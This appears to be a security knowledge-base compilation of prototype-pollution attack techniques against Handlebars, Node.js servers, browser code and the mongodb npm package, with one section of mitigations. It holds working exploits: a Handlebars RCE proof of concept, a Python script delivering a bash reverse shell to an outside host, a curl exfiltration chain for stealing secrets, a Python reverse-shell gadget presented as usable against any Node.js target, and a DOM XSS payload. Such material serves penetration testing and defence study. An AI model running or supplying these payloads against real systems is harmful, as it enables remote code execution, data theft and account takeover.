# Prototype Pollution — Techniques

7 step-by-step write-ups.

## Handlebars Vulnerability Analysis

**Target:** N/A (reference: HACKTRICKS)

The Handlebars template engine is susceptible to a prototype pollution attack. This vulnerability arises from specific functions within the `javascript-compiler.js` file. The `appendContent` function, for instance, concatenates `pendingContent` if it's present, while the `pushSource` function resets `pendingContent` to `undefined` after adding the source.

**Exploitation Process**

The exploitation leverages the AST (Abstract Syntax Tree) produced by Handlebars, following these steps:

1. **Manipulation of the Parser**: Initially, the parser, via the `NumberLiteral` node, enforces that values are numeric. Prototype pollution can circumvent this, enabling the insertion of non-numeric strings.
2. **Handling by the Compiler**: The compiler can process an AST Object or a string template. If `input.type` equals `Program`, the input is treated as pre-parsed, which can be exploited.
3. **Injection of Code**: Through manipulation of `Object.prototype`, one can inject arbitrary code into the template function, which may lead to remote code execution.

An example demonstrating the exploitation of the Handlebars vulnerability:

```javascript
const Handlebars = require("handlebars")

Object.prototype.type = "Program"
Object.prototype.body = [
  {
    type: "MustacheStatement",
    path: 0,
    params: [
      {
        type: "NumberLiteral",
        value:
          "console.log(process.mainModule.require('child_process').execSync('id').toString())",
      },
    ],
    loc: {
      start: 0,
      end: 0,
    },
  },
]

const source = `Hello `
const template = Handlebars.precompile(source)

console.log(eval("(" + template + ")")["main"].toString())
```

This code showcases how an attacker could inject arbitrary code into a Handlebars template.

An issue related to prototype pollution in the `flat` library is documented in its [GitHub issue](https://github.com/hughsk/flat/issues/105).

Example of prototype pollution exploit in Python:

```python
import requests

TARGET_URL = 'http://10.10.10.10:9090'

# make pollution
requests.post(TARGET_URL + '/vulnerable', json = {
    "__proto__.type": "Program",
    "__proto__.body": [{
        "type": "MustacheStatement",
        "path": 0,
        "params": [{
            "type": "NumberLiteral",
            "value": "process.mainModule.require('child_process').execSync(`bash -c 'bash -i >& /dev/tcp/p6.is/3333 0>&1'`)"
        }],
        "loc": {
            "start": 0,
            "end": 0
        }
    }]
})

# execute
requests.get(TARGET_URL)
```
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Preventive Measures

**Target:** N/A (reference: HACKTRICKS)

To reduce the risk of prototype pollution, the strategies listed below can be employed:

1. **Object Immutability**: The `Object.prototype` can be made immutable by applying `Object.freeze`.
2. **Input Validation**: JSON inputs should be rigorously validated against the application's schema.
3. **Safe Merge Functions**: The unsafe use of recursive merge functions should be avoided.
4. **Prototype-less Objects**: Objects without prototype properties can be created using `Object.create(null)`.
5. **Use of Map**: Instead of `Object`, `Map` should be used for storing key-value pairs.
6. **Library Updates**: Security patches can be incorporated by regularly updating libraries.
7. **Linter and Static Analysis Tools**: Use tools like ESLint with appropriate plugins to detect and prevent prototype pollution vulnerabilities.
8. **Code Reviews**: Implement thorough code reviews to identify and remediate potential risks related to prototype pollution.
9. **Security Training**: Educate developers about the risks of prototype pollution and best practices for writing secure code.
10. **Using Libraries with Caution**: Be cautious while using third-party libraries. Assess their security posture and review their code, especially those manipulating objects.
11. **Runtime Protection**: Employ runtime protection mechanisms such as using security-focused npm packages which can detect and prevent prototype pollution attacks.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## prototype pollution

**Target:** N/A (reference: HACKTRICKS)

For a scenario where `__proto__` usage is restricted, modifying a function's prototype is an alternative:

```javascript
function Vehicle(model) {
  this.model = model
}
var car1 = new Vehicle("Tesla Model S")
// Adding properties to the Vehicle prototype
Vehicle.prototype.beep = function () {
  console.log("Beep beep!")
}
car1.beep() // Now works and outputs "Beep beep!"
Vehicle.prototype.hasWheels = true
console.log(car1.hasWheels) // Outputs true

// Alternate method
car1.constructor.prototype.honk = function () {
  console.log("Honk!")
}
car1.constructor.prototype.isElectric = true
```

This affects only objects created from the `Vehicle` constructor, giving them the `beep`, `hasWheels`, `honk`, and `isElectric` properties.

Two methods to globally affect JavaScript objects through prototype pollution include:

1. Polluting the `Object.prototype` directly:

```javascript
Object.prototype.goodbye = function () {
  console.log("Goodbye!")
}
```

2. Polluting the prototype of a constructor for a commonly used structure:

```javascript
var example = { key: "value" }
example.constructor.prototype.greet = function () {
  console.log("Hello!")
}
```

After these operations, every JavaScript object can execute `goodbye` and `greet` methods.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Finding the root cause of Prototype Pollution <a href="#id-5530" id="id-5530"></a>

**Target:** N/A (reference: HACKTRICKS)

Once a prototype pollution vulnerability has been identified by any of the tools, and if the code is not overly complex, you might find the vulnerability by searching for keywords such as `location.hash`, `decodeURIComponent`, `location.search`, `postMessage`, or form-to-object helpers in the Chrome Developer Tools. This approach allows you to pinpoint the vulnerable section of the JavaScript code.

For larger and more complex codebases, a straightforward method to discover the vulnerable code involves the following steps:

1. Use a tool to identify a vulnerability and obtain a payload designed to set a property in the constructor. An example provided by ppmap might look like: `constructor[prototype][ppmap]=reserved`.
2. Set a breakpoint at the first line of JavaScript code that will execute on the page. Refresh the page with the payload, pausing the execution at this breakpoint.
3. While the JavaScript execution is paused, execute the following script in the JS console. This script will signal when the 'ppmap' property is created, aiding in locating its origin:

```javascript
function debugAccess(obj, prop, debugGet = true) {
  var origValue = obj[prop]

Object.defineProperty(obj, prop, {
    get: function () {
      if (debugGet) debugger
      return origValue
    },
    set: function (val) {
      debugger
      origValue = val
    },
  })
}

debugAccess(Object.prototype, "ppmap")
```

4. Navigate back to the **Sources** tab and select “Resume script execution”. The JavaScript will continue executing, and the 'ppmap' property will be polluted as expected. Utilizing the provided snippet facilitates the identification of the exact location where the 'ppmap' property is polluted. By examining the **Call Stack**, different stacks where the pollution occurred can be observed.

When deciding which stack to investigate, it is often useful to target stacks associated with JavaScript library files, as prototype pollution frequently occurs within these libraries. Identify the relevant stack by examining its attachment to library files (visible on the right side, similar to an image provided for guidance). In scenarios with multiple stacks, such as those on lines 4 and 6, the logical choice is the stack on line 4, as it represents the initial occurrence of pollution and thereby the root cause of the vulnerability. Clicking on the stack will direct you to the vulnerable code.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Client-side Prototype Pollution — DOM XSS

**Target:** N/A (reference: personal security KB)

1. Fetch all JS files — look for deparam, jQuery.extend, lodash.merge, Zepto, or any recursive object merge
2. Confirm source: test ?__proto__[testprop]=polluted then evaluate ({}).testprop in browser
3. Identify ALL sinks: search JS for properties read from config/options objects
4. Note any Object.defineProperty patches — these only protect specific own properties
5. Scan gadget candidates in isolated fresh pages (fresh prototype per page)
6. Use puppeteer with dialog listener to detect alert() firing
7. Final payload: ?__proto__[GADGET]=data:,alert(1)&search=x

Root cause: N/A (reference technique, no target context)

---

## Server-side Prototype Pollution (SSPP) — Node.js

**Target:** N/A (reference: personal security KB)

1. Find JSON body endpoint that merges user input server-side (e.g. change-address, profile update)
2. Confirm SSPP non-destructively: pollute json spaces:10, check if response JSON is indented
3. Escalate: pollute isAdmin:true, access /admin panel
4. Find job/task endpoint that spawns child processes
5. For data exfil: pollute shell:vim + input with curl exfil command piped to Burp Collaborator
6. Trigger jobs — jobs will fail (expected) but Collaborator will receive the POST
7. Poll Burp Collaborator → POST request arrives with base64 body
8. base64 -d the body → secret value
9. POST /submitSolution with application/x-www-form-urlencoded

Root cause: N/A (reference technique, no target context)

---

## mongodb NPM package PP gadget - mongocryptdSpawnPath/SpawnArgs into child_process.spawn (RCE)

**Target:** mongodb NPM package v6.6.2 (library gadget; reported via HackerOne to MongoDB)

**Severity/Bounty:** RCE gadget (report closed informative - depends on the app having a PP source and using this library)

1. The gadget lives in mongodb/lib/client-side-encryption/mongocryptd_manager.js (client-side field encryption support).
2. Sink (line 37): spawn(cmdName, this.spawnArgs) imported from child_process - cmdName is set from this.spawnPath.
3. Gadgets: line 16 sets this.spawnPath = extraOptions.mongocryptdSpawnPath, line 19 fills this.spawnArgs from extraOptions.mongocryptdSpawnArgs - the constructor does NOT check these are own-properties of extraOptions, so missing properties are looked up on the (pollutable) global prototype.
4. Exploit shape - in a Node.js app with a prototype-pollution source, pollute BEFORE MongoClient is initialized: autoEncryption.__proto__.mongocryptdSpawnPath = 'python'; autoEncryption.__proto__.mongocryptdSpawnArgs = ['-c', '<python reverse-shell: import socket,subprocess,os; s=socket.socket(...); s.connect(("127.0.0.1",9001)); os.dup2 x3; subprocess.call(["/bin/sh","-i"])'];
5. The library appends '--idleShutdownTimeoutSecs 60' to the spawned command - with some binaries (curl) the dangling option causes an error; workaround: add -d after the URL so the dangling option becomes the request body.
6. Full PoC: example app at pastebin.com/YAewQa3f and docker image at github.com/vuusale/proto-gadget-mongodb; netcat listener catches the shell.
7. Vendor response: closed informative (exploitation requires the application to both use this library path and have a PP source); the author filed a GitHub PR adding hasOwnProperty checks on the two gadget properties.
8. Technique: (1) this is a ready-made RCE gadget for ANY Node.js target where you have prototype pollution and the app uses mongodb with client-side encryption - memorize the two property names; (2) the discovery method is general: pick the dangerous sink (child_process.spawn), trace arguments backwards to constructor-assigned properties that lack own-property checks - those are prototype-pollution gadgets; (3) 'informative' grading on library gadgets is common - the gadget is still a real escalation step for your PP findings on apps that use the library.

Root cause: The mongocryptd manager in the mongodb NPM package read mongocryptdSpawnPath and mongocryptdSpawnArgs from an options object without own-property checks, so prototype pollution could supply arbitrary binary path and arguments to a child_process.spawn call, yielding remote code execution.

> Source: https://medium.com/@vuusale/brand-new-prototype-pollution-gadget-in-mongodb-leading-to-rce-8c5e0087c15e
